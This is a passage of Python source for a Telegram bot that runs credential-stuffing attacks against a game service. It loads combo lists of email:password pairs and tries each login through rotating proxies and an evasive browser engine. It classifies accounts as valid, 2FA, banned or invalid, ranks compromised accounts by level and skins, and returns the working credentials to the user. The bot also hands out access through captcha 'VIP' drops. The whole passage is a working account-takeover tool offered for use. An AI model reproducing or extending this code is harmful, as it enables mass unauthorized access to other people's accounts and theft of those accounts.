        if p and not p.startswith("#"): proxies.append(p)
    return proxies

# ═══════════════════════════════════════════════════════════════════════
#  CLASSIFY & PARSING
# ═══════════════════════════════════════════════════════════════════════
_ACCT_RE = re.compile(r"^([^:|\s]+)[:|](.+)$")

def parse_accounts(text):
    out = []
    for line in (text or "").splitlines():
        s = line.strip()
        if not s or s.startswith("#"): continue
        m = _ACCT_RE.match(s)
        if m: out.append((m.group(1), m.group(2).strip()))
    return out

def _classify_raw_body(raw):
    extra = {}
    m = re.search(r'code["\']?\s*[:=]\s*(-?\d+|"\d+")', raw, re.IGNORECASE)
    if m:
        try:
            if int(m.group(1).strip('"')) in (0, 200):
                return ("valid", raw[:150], extra)
        except ValueError: pass
    low = raw.lower()
    
    if any(k in low for k in ("2fa", "verification", "verify", "email code", "auth code", "mfa", "authenticator", "emailcode", "needemail")):
        return ("2fa", raw[:150], extra)
        
    if "ban" in low: return ("ban", raw[:150], extra)
    if any(k in low for k in ("success", "logged in", "welcome")): return ("valid", raw[:150], extra)
    if any(k in low for k in ("invalid", "incorrect", "wrong password", "failed",
                              "unauthorized", "not found", "bad password",
                              "wrong credential")): return ("invalid", raw[:150], extra)
    return ("error", f"non-json body: {raw[:150]}", extra)

def _get_dict(d, *keys):
    if not isinstance(d, dict): return None
    for k in keys:
        v = d.get(k)
        if isinstance(v, dict) and v: return v
    return None

def _is_success_code(code):
    if isinstance(code, bool): return False
    return code in (0, 200, "0", "200")

_INVALID_KEYWORDS = (
    "invalid", "incorrect", "wrong password", "wrong_pass", "bad password",
    "wrong credential", "incorrect password", "not found", "not exist",
    "user not exist", "account not exist", "unauthorized",
    "authentication failed", "login failed", "failed to login",
    "user does not exist", "no such user", "bad credentials",
)
_SUCCESS_KEYWORDS = ("success", "logged in", "login ok", "welcome", "authenticated")
_2FA_KEYWORDS = (
    "2fa", "verification", "verify", "email code", "auth code", 
    "mfa", "authenticator", "email_code", "verification_code",
    "emailcode", "needemail"
)

def classify(status_code, body):
    if not body: return ("error", "empty response", {})
    t = body.lstrip()
    if not t.startswith("{"): return ("error", f"non-json {status_code}", {})
    try: wrapper = json.loads(t)
    except Exception: return ("error", "bad json", {})

    if "ok" in wrapper:
        if not wrapper.get("ok"):
            return ("error", str(wrapper.get("error", "unknown")), {})
        inner = wrapper.get("body", "")
        if not inner: j = wrapper
        elif isinstance(inner, str):
            try: j = json.loads(inner)
            except Exception: return _classify_raw_body(inner)
        else: j = inner
    else: j = wrapper

    r = j.get("Result") if isinstance(j.get("Result"), dict) else j.get("result")
    if isinstance(r, str):
        try: r = json.loads(r)
        except Exception: r = None
    if not isinstance(r, dict): r = j if isinstance(j, dict) else {}

    code = r.get("code", j.get("code"))
    msg  = str(r.get("msg") or r.get("message") or r.get("detail") or
               j.get("msg") or j.get("message") or j.get("detail") or "")
    status_field  = r.get("status",  j.get("status"))
    success_field = r.get("success", j.get("success"))

    data_src = (
        _get_dict(r, "data", "Data", "user", "User", "info", "Info",
                     "account", "Account", "player", "Player") or
        _get_dict(j, "data", "Data", "user", "User", "info", "Info",
                     "account", "Account", "player", "Player") or
        (r if isinstance(r, dict) and r else {})
    )

    extra = {'level': 0, 'collector': "New Collector", 'skins': 0, 'heroes': 0}
    has_player_data = False
    if isinstance(data_src, dict):
        try: extra['level'] = int(data_src.get("level", data_src.get("Level", 0)) or 0)
        except (ValueError, TypeError): extra['level'] = 0
        extra['collector'] = (data_src.get("collector_tier") or data_src.get("collectorTier") or
                              data_src.get("collector") or "New Collector")
        extra['skins']  = (data_src.get("skin_count") or data_src.get("skinCount") or
                           data_src.get("skins") or 0)
        extra['heroes'] = (data_src.get("hero_count") or data_src.get("heroCount") or
                           data_src.get("heroes") or 0)
        nickname = (data_src.get("nickname") or data_src.get("name") or
                    data_src.get("ign") or data_src.get("username"))
        level_val = data_src.get("level") or data_src.get("Level")
        if nickname and isinstance(nickname, str) and nickname.strip(): has_player_data = True
        elif isinstance(level_val, (int, float)) and level_val > 0: has_player_data = True

    combined_low = f"{msg} {status_field} {success_field}".lower()
    
    if any(k in combined_low for k in _2FA_KEYWORDS) or code in (1009, 1010, 1086):
        return ("2fa", f"2FA Required ({msg})", extra)
        
    if "ban" in combined_low or r.get("ban_reason") or j.get("ban_reason"):
        reason = r.get("ban_reason") or j.get("ban_reason")
        return ("ban", f"Reason: {reason}", extra)
        
    has_invalid_kw = any(k in combined_low for k in _INVALID_KEYWORDS)
    has_success_kw = any(k in combined_low for k in _SUCCESS_KEYWORDS)
    
    if has_invalid_kw: return ("invalid", msg or "invalid credentials", extra)
    if status_field in ("fail", "failed", "error", "false", 0, "0", False) \
       and not isinstance(status_field, bool):
        return ("invalid", msg or f"status={status_field}", extra)
    if status_field is False: return ("invalid", msg or "status=false", extra)
    if success_field is False or success_field in (0, "0", "false", "False"):
        return ("invalid", msg or "success=false", extra)
    if _is_success_code(code): return ("valid", "Success", extra)
    if status_field in ("success", "ok", "true", "1", 1, True): return ("valid", "Success", extra)
    if success_field is True or success_field in (1, "1", "true", "True"): return ("valid", "Success", extra)
    if has_player_data: return ("valid", "Success (player data)", extra)
    if has_success_kw:  return ("valid", "Success", extra)
    if code is not None and not isinstance(code, bool):
        return ("invalid", f"code={code} msg={msg}", extra)

    snippet = json.dumps(j)[:200] if isinstance(j, dict) else str(j)[:200]
    return ("error", f"unrecognized response: {snippet}", extra)

# ───────────────────────────── BULK CHECK ─────────────────────────────
@dataclass
class BulkJob:
    user_id: int
    chat_id: int
    user_name: str
    user_username: str
    proxies: list = field(default_factory=list)
    msg_id: int = 0
    file_name: str = "part 1.txt"
    total: int = 0
    done: int = 0
    hits: int = 0
    invalid: int = 0
    twofa: int = 0
    banned: int = 0
    errored: int = 0
    started: float = 0.0
    cancelled: bool = False
    results: list = field(default_factory=list)
    last_edit: float = 0.0
    slowest: float = 0.0
    collectors: list = field(default_factory=list)

def get_job(uid):
    with _jobs_lock: return _jobs.get(uid)

def put_job(uid, job):
    with _jobs_lock:
        if job is None: _jobs.pop(uid, None)
        else: _jobs[uid] = job

class RateLimiter:
    def __init__(self, rps):
        self.interval = 1.0 / max(rps, 0.01)
        self.last = 0.0
        self.lock = threading.Lock()
    def acquire(self):
        with self.lock:
            wait = self.interval - (time.monotonic() - self.last)
            if wait > 0: time.sleep(wait)
            self.last = time.monotonic()

def fmt_secs(s):
    s = int(s)
    if s < 60: return f"{s}s"
    if s < 3600: return f"{s//60}m {s%60}s"
    return f"{s//3600}h {(s%3600)//60}m"

def run_bulk(job, accounts):
    limiter = RateLimiter(RPS)
    lock = threading.Lock()
    def one(item):
        if job.cancelled: return
        acct, pwd = item
        limiter.acquire()
        if job.cancelled: return

        # Fallback logic: User uploaded -> Local proxies.txt -> No proxy
        if job.proxies:
            proxy = random.choice(job.proxies)
        elif PROXIES:
            proxy = random.choice(PROXIES)
        else:
            proxy = None

        t0 = time.time()
        try:
            res = backend.login(acct, pwd, proxy)
            kind, detail, extra = classify(res["status"], res["text"])
        except Exception as e:
            kind, detail, extra = ("error", str(e), {})
        dt = time.time() - t0

        with lock:
            job.done += 1
            if dt > job.slowest: job.slowest = dt
            if kind == "valid":
                job.hits += 1
                job.collectors.append((extra.get('level', 0),
                    f"Lv {extra.get('level', 0)} · {extra.get('collector')} · "
                    f"{extra.get('skins')} skins · {extra.get('heroes')} heroes"))
                job.collectors.sort(key=lambda x: -x[0])
                job.collectors = job.collectors[:3]
            elif kind == "invalid": job.invalid += 1
            elif kind == "2fa": job.twofa += 1
            elif kind == "ban": job.banned += 1
            else: job.errored += 1
            job.results.append((acct, pwd, kind, detail))

        backend.verdict("invalid" if kind in ("invalid", "2fa", "ban") else kind)
        if time.time() - job.last_edit > 3 or job.done == job.total or job.cancelled:
            job.last_edit = time.time()
            do_edit(job)

    try:
        with ThreadPoolExecutor(max_workers=CONCURRENCY) as ex:
            futures = [ex.submit(one, item) for item in accounts if not job.cancelled]
            for f in futures: f.result()
    finally:
        do_edit(job, final=True)
        body = "\n".join(f"{a}:{p}|{k.upper()}|{d}" for a, p, k, d in job.results) + "\n"
        send_doc(job.chat_id, f"results_{int(time.time())}.txt", body.encode('utf-8'))
        put_job(job.user_id, None)

def do_edit(job, final=False):
    if not job.msg_id: return
    pct = (job.done / job.total * 100) if job.total else 0
    el = time.time() - job.started
    avg_time = el / job.done if job.done else 0
    bar = "█" * int(pct / 100 * 12) + "░" * (12 - int(pct / 100 * 12))
    title = "COMPLETED" if final else ("STOPPED" if job.cancelled else "CHECKING")
    c_list = "\n".join(f"{i+1}. {c[1]}" for i, c in enumerate(job.collectors)) or "No data"
    proxy_info = f"🔌 Proxies: {len(job.proxies) if job.proxies else len(PROXIES)}\n"

    txt = (
        f"<b>{title} - [@{_bot_username}] {job.file_name}</b>\n"
        f"Mode: Info Mode\n"
        f"Name: {job.user_name} · Username: @{job.user_username} · ID: {job.user_id}\n"
        f"{proxy_info}"
        f"<code>{bar}</code>\n"
        f"{job.done:,}/{job.total:,} checked ({pct:.1f}%)\n"
        f"<b>HITS:</b> {job.hits:,}\n"
        f"INVALID: {job.invalid:,} · 2FA: {job.twofa:,} · BANNED: {job.banned:,} · ERRORS: {job.errored:,}\n"
        f"🏆 <b>TOP 3 COLLECTORS</b>\n{c_list}\n"
        f"Timing: avg {avg_time:.1f}s/check · slowest {job.slowest:.1f}s · total {fmt_secs(el)}"
    )
    edit(job.chat_id, job.msg_id, txt)

# ───────────────────────────── GAME LOGIC ─────────────────────────────
def gen_hard_math():
    a, b, c = random.randint(12, 45), random.randint(3, 9), random.randint(100, 400)
    op1 = random.choice(['+', '-'])
    op2 = random.choice(['*', '/'])
    if op2 == '*':
        eq = f"({a} * {b}) {op1} {c}"; ans = str(eval(eq))
    else:
        c = c - (c % b); eq = f"({a} {op1} {c}) / {b}"; ans = str(eval(eq))
    return eq + " = ?", ans

def update_game_message(math_msg_id):
    with _games_lock:
        game = active_maths.get(math_msg_id)
        if not game: return
        left = max(0, int(game['expires'] - time.time()))
        claimed_count = len(game['claimed'])
        max_slots = game['max_slots']
        if left == 0: status = "🔴 STATUS: EXPIRED"
        elif claimed_count >= max_slots: status = "🔴 STATUS: ALL SLOTS CLAIMED"
        else: status = "🟢 STATUS: AVAILABLE"
        claimed_str = "\n".join(f"{i+1}. {u}" for i, u in enumerate(game['claimed'])) or "<i>No one yet</i>"
        claimed_str = claimed_str.replace("<", "&lt;").replace(">", "&gt;")
        caption = (
            f"🎁 <b>WHITELIST SLOT DROP</b>\n"
            f"────────────────────\n"
            f"{status}\n"
            f"⏱ Duration: 1h\n"
            f"⏳ Slots: {claimed_count}/{max_slots} claimed ({max_slots - claimed_count} left)\n"
            f"⌛ Time Left: {left}s\n"
            f"🏆 <b>Claimed By:</b>\n{claimed_str}"
        )
    edit_caption(game['chat_id'], math_msg_id, caption)

def game_timer_thread():
    while True:
        time.sleep(5)
        with _games_lock: math_ids = list(active_maths.keys())
        for mid in math_ids: update_game_message(mid)

threading.Thread(target=game_timer_thread, daemon=True).start()

def start_game(msg):
    uid = msg["from"]["id"]; chat_id = msg["chat"]["id"]; chat_type = msg["chat"]["type"]
    if uid != ADMIN_ID: return send(chat_id, "⚠️ Only the Admin can start a game.")
    target_chat = ALLOWED_GROUP_ID if chat_type == "private" else chat_id
    with _games_lock:
        for g in active_maths.values():
            if g['expires'] > time.time() and len(g['claimed']) < g['max_slots']:
                return send(chat_id, "⚠️ A game is already running. Wait or /stopgame.")
    eq, ans = gen_hard_math(); img = gen_math_image(eq)
    initial_caption = (
        f"🎁 <b>WHITELIST SLOT DROP</b>\n"
        f"────────────────────\n"
        f"🟢 STATUS: AVAILABLE\n⏱ Duration: 1h\n"
        f"⏳ Slots: 0/2 claimed (2 left)\n⌛ Time Left: 3600s\n"
        f"🏆 <b>Claimed By:</b>\n<i>No one yet</i>"
    )
    res = send_photo(target_chat, img, caption=initial_caption)
    if not res.get("ok"): return send(chat_id, "Failed to send image.")
    math_mid = res["result"]["message_id"]
    with _games_lock:
        active_maths[math_mid] = {
            "ans": ans, "chat_id": target_chat, "expires": time.time() + 3600,
            "max_slots": 2, "claimed": [], "captcha_users": set(), "failed_users": set()
        }
    if chat_type == "private": send(chat_id, f"✅ Game successfully sent to {target_chat}!")

def handle_game_reply(msg):
    rtm = msg.get("reply_to_message")
    if not rtm: return False
    mid = rtm["message_id"]; uid = msg["from"]["id"]; chat_id = msg["chat"]["id"]
    text = msg.get("text", "").strip()
    uname = msg["from"].get("username") or msg["from"].get("first_name", str(uid))

    pass_action, cap_action = None, None
    cap_parent_mid = None; cap_username = None

    with _games_lock:
        math_game = active_maths.get(mid)
        captcha_game = active_captchas.get(mid)
        if math_game:
            if time.time() > math_game['expires']: pass_action = "expired"
            elif len(math_game['claimed']) >= math_game['max_slots']: pass_action = "claimed"
            elif uid in math_game['failed_users']: pass_action = "already_failed"
            elif uid in math_game['captcha_users']: pass_action = "already_has_captcha"
            else:
                if text == math_game['ans']:
                    math_game['captcha_users'].add(uid); pass_action = "correct"
                else:
                    math_game['failed_users'].add(uid); pass_action = "wrong"
        if captcha_game:
            cap_parent_mid = captcha_game['parent_math']; cap_username = captcha_game['username']
            if time.time() > captcha_game['expires']: cap_action = "expired"
            elif captcha_game['uid'] != uid: cap_action = "not_yours"
            else:
                if text.upper() == captcha_game['ans']:
                    cap_action = "correct"; del active_captchas[mid]
                else:
                    cap_action = "wrong"; del active_captchas[mid]
                    parent = active_maths.get(captcha_game['parent_math'])
                    if parent: parent['failed_users'].add(uid)

    if math_game:
        if pass_action == "expired": return send(chat_id, "❌ Game expired.", reply_to=msg["message_id"])
        if pass_action == "claimed": return send(chat_id, "❌ Slots claimed.", reply_to=msg["message_id"])
        if pass_action == "already_failed": return send(chat_id, "❌ You already failed this game. No second chances.", reply_to=msg["message_id"])
        if pass_action == "already_has_captcha": return send(chat_id, "⚠️ You already answered the math! Check your captcha above.", reply_to=msg["message_id"])
        if pass_action == "wrong": return send(chat_id, "❌ Wrong math answer. You have been disqualified. No second chances.", reply_to=msg["message_id"])
        if pass_action == "correct":
            cap_ans = "".join(random.choices(string.ascii_uppercase + string.digits, k=5))
            cap_res = send_photo(chat_id, gen_captcha_image(cap_ans),
                                 caption="✅ <b>Correct!</b>\nNow reply to THIS message with the Captcha to claim your slot.",
                                 reply_to=msg["message_id"])
            if cap_res.get("ok"):
                with _games_lock:
                    active_captchas[cap_res["result"]["message_id"]] = {
                        "uid": uid, "ans": cap_ans, "parent_math": mid, "chat_id": chat_id,
                        "username": f"@{uname}" if msg["from"].get("username") else uname,
                        "expires": time.time() + 300
                    }
            return True

    if captcha_game:
        if cap_action == "expired": return send(chat_id, "❌ Captcha expired.", reply_to=msg["message_id"])
        if cap_action == "not_yours": return send(chat_id, "⚠️ This captcha is not for you!", reply_to=msg["message_id"])
        if cap_action == "wrong": return send(chat_id, "❌ Wrong captcha. You have been disqualified. No second chances.", reply_to=msg["message_id"])
        if cap_action == "correct":
            db_set_vip(uid, 1, uname)
            with _games_lock:
                parent = active_maths.get(cap_parent_mid)
                if parent: parent['claimed'].append(cap_username)
            update_game_message(cap_parent_mid)
            return send(chat_id, f"✅ <b>CAPTCHA CORRECT!</b>\nUser {cap_username} claimed a WHITELIST slot (1h)!", reply_to=msg["message_id"])
    return False

def cmd_stopgame(msg):
    if msg["from"]["id"] != ADMIN_ID: return
    with _games_lock:
        active_maths.clear(); active_captchas.clear()
    send(msg["chat"]["id"], "🛑 All active games stopped.")

# ───────────────────────────── COMMANDS ─────────────────────────────
def cmd_addvip(msg, args):
    if msg["from"]["id"] != ADMIN_ID: return send(msg["chat"]["id"], "⚠️ Admin only.")
    parts = args.split()
    if len(parts) < 2: return send(msg["chat"]["id"], "Usage: /addvip <user_id> <hours>")
    try:
        target_uid = int(parts[0]); hours = float(parts[1])
        if db_set_vip(target_uid, hours, "AdminAssigned"):
            send(msg["chat"]["id"], f"✅ Successfully added {hours} hours VIP to <code>{target_uid}</code>.")
        else: send(msg["chat"]["id"], "❌ Database error.")
    except ValueError:
        send(msg["chat"]["id"], "❌ Invalid ID or hours.")

def cmd_setgroup(msg):
    if msg["from"]["id"] != ADMIN_ID: return send(msg["chat"]["id"], "⚠️ Admin only.")
    chat_id = msg["chat"]["id"]
    global ALLOWED_GROUP_ID
    ALLOWED_GROUP_ID = str(chat_id)
    send(chat_id, f"✅ Group locked to ID: <code>{ALLOWED_GROUP_ID}</code>. Bot will now only work here.")

def cmd_browser_reset(msg):
    if msg["from"]["id"] != ADMIN_ID: return send(msg["chat"]["id"], "⚠️ Admin only.")
    send(msg["chat"]["id"], "🔄 Resetting browser warm pool...")
    _watchdog_reset_pool()

def cmd_check(msg, args):
    uid, chat = msg["from"]["id"], msg["chat"]["id"]
    if not can_check(uid): return send(chat, "⚠️ <b>Access Denied!</b>\nWin a /game to get VIP!")

    rem = check_cooldown(uid, "check")
    if rem > 0: return send(chat, f"⏳ Cooldown! Wait {int(rem)}s.")

    accts = parse_accounts(args)
    if not accts: return send(chat, "Usage: /check email:pass")

    acct, pwd = accts[0]
    proxy = random.choice(PROXIES) if PROXIES else None
    m = send(chat, f"🔍 Checking <code>{acct}</code> (browser)...")
    res = backend.login(acct, pwd, proxy)
    kind, detail, extra = classify(res["status"], res["text"])
    icon = {"valid": "✅", "invalid": "❌", "2fa": "🔐", "ban": "🚫", "error": "⚠️"}[kind]
    edit(chat, (m.get("result") or {}).get("message_id"),
         f"{icon} <b>{kind.upper()}</b>\n<code>{acct}:{pwd}</code>\nDetail: {detail}")

def start_bulk_job(uid, chat, accounts, filename, proxies=None):
    user_name, user_username = "User", "Username"
    try:
        r = api("getChat", chat_id=uid)
        if r.get("ok"):
            user_name = r["result"].get("first_name", "User")
            user_username = r["result"].get("username", "Username")
    except: pass
    job = BulkJob(
        user_id=uid, chat_id=chat, total=len(accounts), started=time.time(),
        file_name=filename, user_name=user_name, user_username=user_username, proxies=proxies or []
    )
    put_job(uid, job)
    m = send(chat, f"Initializing browser check for {len(accounts)} accounts...")
    job.msg_id = (m.get("result") or {}).get("message_id", 0)
    threading.Thread(target=run_bulk, args=(job, accounts), daemon=True).start()

def cmd_bulk(msg, args):
    uid, chat = msg["from"]["id"], msg["chat"]["id"]
    if not can_check(uid): return send(chat, "⚠️ <b>Access Denied!</b>\nWin a /game to get VIP!")
    rem = check_cooldown(uid, "bulk")
    if rem > 0: return send(chat, f"⏳ Cooldown! Wait {int(rem)}s.")
    if get_job(uid): return send(chat, "Job already running. Use /stop.")

    accounts, filename = [], "part 1.txt"
    rt = msg.get("reply_to_message") or {}
    if rt.get("document"):
        filename = rt["document"].get("file_name", "part 1.txt")
        file_id = rt["document"]["file_id"]
        r = requests.get(f"{API}/getFile", params={"file_id": file_id}, timeout=15).json()
        if r.get("ok"):
            raw = requests.get(f"{FILE_API}/{r['result']['file_path']}", timeout=60).content.decode("utf-8", "ignore")
            accounts = parse_accounts(raw)
    elif args.strip():
        accounts = parse_accounts(args)
    if not accounts: return send(chat, "Reply to a .txt file or paste lines.")

    with _games_lock:
        awaiting_proxies[uid] = {"accounts": accounts, "filename": filename, "chat_id": chat}
    
    send(chat, "📁 <b>Combo file loaded!</b>\n\n"
               "Send or reply with a <code>.txt</code> proxy file "
               "(<code>ip:port</code> or <code>user:pass@ip:port</code>),\n"
               "or /skip to run using your default proxies (or no proxies).")

def cmd_skip(msg):
    uid, chat = msg["from"]["id"], msg["chat"]["id"]
    with _games_lock: pending = awaiting_proxies.pop(uid, None)
    if not pending: return send(chat, "❌ No pending combo file found.")
    start_bulk_job(uid, chat, pending["accounts"], pending["filename"], proxies=[])

def handle_proxy_file(msg):
    uid, chat = msg["from"]["id"], msg["chat"]["id"]
    with _games_lock: pending = awaiting_proxies.get(uid)
    if not pending: return False
    doc = msg.get("document")
    if not doc or not doc.get("file_name", "").endswith(".txt"): return False
    file_id = doc["file_id"]
    r = requests.get(f"{API}/getFile", params={"file_id": file_id}, timeout=15).json()
    if not r.get("ok"): return False
    raw = requests.get(f"{FILE_API}/{r['result']['file_path']}", timeout=60).content.decode("utf-8", "ignore")
    proxies = parse_proxies(raw)
    if not proxies:
        send(chat, "❌ Proxy file is empty. Upload a valid file or /skip.")
        return True
    with _games_lock: awaiting_proxies.pop(uid, None)
    send(chat, f"✅ Loaded {len(proxies)} proxies! Starting browser check...")
    start_bulk_job(uid, chat, pending["accounts"], pending["filename"], proxies=proxies)
    return True

def cmd_stop(msg):
    job = get_job(msg["from"]["id"])
    if not job: return send(msg["chat"]["id"], "❌ No active job.")
    job.cancelled = True
    send(msg["chat"]["id"], "🛑 Stopping check...")

# ───────────────────────────── DISPATCHER ─────────────────────────────
def handle_update(upd):
    try:
        msg = upd.get("message") or upd.get("edited_message")
        if not msg: return
        chat = msg["chat"]
        chat_id, chat_type, uname = chat["id"], chat["type"], chat.get("username", "").lower()
        uid = msg["from"]["id"]

        threading.Thread(target=db_update_user,
                         args=(uid, msg["from"].get("username", "Unknown")), daemon=True).start()

        if chat_type in ("group", "supergroup"):
            if str(chat_id) != str(ALLOWED_GROUP_ID) and uname != "etoshim":
                return

        text = msg.get("text") or ""
        if msg.get("document") and handle_proxy_file(msg): return
        if msg.get("reply_to_message") and handle_game_reply(msg): return

        if text.startswith("/"):
            parts = text.split(None, 1)
            cmd, args = parts[0].split("@")[0].lower(), (parts[1] if len(parts) > 1 else "")
            if   cmd == "/start":    send(chat_id, "Welcome! Use /check or /bulk.")
            elif cmd == "/game":     start_game(msg)
            elif cmd == "/check":    cmd_check(msg, args)
            elif cmd == "/bulk":     cmd_bulk(msg, args)
            elif cmd == "/skip":     cmd_skip(msg)
            elif cmd == "/stop":     cmd_stop(msg)
            elif cmd == "/stopgame": cmd_stopgame(msg)
            elif cmd == "/addvip":   cmd_addvip(msg, args)
            elif cmd == "/setgroup": cmd_setgroup(msg)
            elif cmd == "/browserreset": cmd_browser_reset(msg)
        elif msg.get("document") or _ACCT_RE.match(text):
            cmd_bulk(msg, text)
    except Exception as e:
        LOG.exception("handle_update: %s", e)

def main():
    global _bot_username
    me = requests.get(f"{API}/getMe", timeout=10).json()
    _bot_username = me['result']['username']
    print(f"Bot @{_bot_username} running.")

    # Start port 5556 web server
    threading.Thread(target=run_web_server, daemon=True).start()
    print(f"  \033[92m* Web server running on port {PORT}\033[0m", flush=True)

    if _HAS_BROWSER:
        try:
            _ensure_waf_loop()
            loop = _waf_loop
            asyncio.run_coroutine_threadsafe(_init_warm_pool(), loop)
            print(f"  \033[92m* Browser engine starting (warm size: {WARM_SIZE}, concurrency: {CONCURRENCY})\033[0m", flush=True)
        except Exception as e:
            print(f"  \033[91m* Browser init failed: {e}\033[0m", flush=True)
    else:
        print("  \033[91m* cloakbrowser missing — /check and /bulk will fail\033[0m", flush=True)

    offset = 0
    while True:
        try:
            r = requests.get(f"{API}/getUpdates", params={"offset": offset, "timeout": 30}, timeout=40)
            data = r.json()
            if not data.get("ok"): time.sleep(2); continue
            for upd in data.get("result", []):
                offset = upd["update_id"] + 1
                threading.Thread(target=handle_update, args=(upd,), daemon=True).start()
        except Exception:
            time.sleep(2)

if __name__ == "__main__":
    main()
